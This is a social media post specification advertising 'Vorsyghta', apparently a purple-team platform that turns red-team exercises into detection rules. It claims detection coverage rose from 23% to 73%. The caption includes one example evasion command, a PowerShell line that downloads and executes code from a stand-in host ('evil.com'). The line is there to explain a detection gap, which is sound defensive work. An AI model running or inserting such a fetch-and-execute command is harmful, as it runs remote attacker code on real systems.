# Instagram Feed Post 6: I_DID_THIS_WHAT_HAPPENED (8.9x Reach)
**Format:** `I [Did This] and [What Happened]`
**Dimensions:** 1080×1080
**Hook:** 50 exercises terminal output

---

## Visual Design Spec

### Layout: Terminal Output Style with Key Metrics
```
┌─────────────────────────────────────────────────────────────┐
│  I RAN 50 RED TEAM EXERCISES AGAINST ENTERPRISE ENVIRONMENTS│
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │ $ vorsyghta exercise run --teams all --iterations 50 │   │
│  │                                                       │   │
│  │ [Red]   Planning: T1566→T1059→T1003→T1505 ✓          │   │
│  │ [Blue]  Alerts: Splunk/Sentinel/Elastic ✓            │   │
│  │ [Purple] Correlation: 77% technique gap rate         │   │
│  │ [Green]  Remediation: Auto-tickets with PoC ✓        │   │
│  │ [Black]  Score: Mean 8.2/10                          │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  KEY FINDING: Blue team caught only 23% of techniques│   │
│  │                                                       │   │
│  │  Root cause: Rules written against ATT&CK definitions │   │
│  │  Not against YOUR environment's actual TTP execution  │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  THE FIX: Purple Team feedback loop                   │   │
│  │                                                       │   │
│  │  Red executes → Blue alerts → Purple correlates      │   │
│  │  → Sigma generated with EXACT command line as test   │   │
│  │                                                       │   │
│  │  RESULT: 23% → 73% detection coverage in ONE cycle  │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  The problem isn't tools. It's the missing feedback loop.   │
│                                                             │
│  #DetectionEngineering #PurpleTeam #RedTeam #ContinuousValidation #Vorsyghta │
└─────────────────────────────────────────────────────────────┘
```

---

## Color Palette
- **Terminal:** #0A0E1A bg, #00D4AA success, #FF6B35 warning, #FFD700 key finding
- **Key Finding Box:** #FFD700 border, #1A1F2E bg
- **Fix Box:** #00D4AA border, #0A0E1A bg
- **Background:** #0A0E1A

---

## Caption

**I Ran 50 Red Team Exercises Against Enterprise Environments and the Blue Team Caught 23% of Techniques**

The problem isn't tools. Every SOC has Splunk/Sentinel/Elastic + CrowdStrike/SentinelOne + 200+ Sigma rules.

The problem: Rules are written against ATT&CK definitions, not *your* environment's actual TTP execution.

Red runs T1059.001 (PowerShell). Blue has rule for `powershell.exe -enc`.
Attacker uses `pwsh -c "IEX (iwr evil.com)"`. Rule misses. Detection gap.

This happens 77% of the time. Not because rules are bad. Because there's no feedback loop.

**I built Vorsyghta to close that loop:**
Red executes → Blue alerts → Purple correlates → Rules auto-generated with *actual command lines from the attack*.

Result: Detection coverage 23% → 73% in one exercise cycle. Rules carry technique_id, tactic, test_case, FP_estimate.

The platform now does 7 things. Open core (Apache 2.0). Commercial modules for enterprise.

#DetectionEngineering #PurpleTeam #RedTeam #ContinuousValidation #Vorsyghta #DetectionEngineering #PurpleTeam #RedTeam #ContinuousValidation #SecurityMetrics #FeedbackLoop #MITRE #Sigma #SIEM

---

## Hashtags
#DetectionEngineering #PurpleTeam #RedTeam #ContinuousValidation #Vorsyghta #SecurityMetrics #FeedbackLoop #MITRE #Sigma #SIEM #SOAR #BlueTeam #CyberSecurity #OpenSource #MeasuredNotMarketing

---

## Story Sticker Prompts
- Question: "What's your actual detection rate? Not the dashboard number."
- Poll: "Do you have a Purple Team feedback loop? Yes / No / Building one"
- Link: vorsyghta.com/purple-team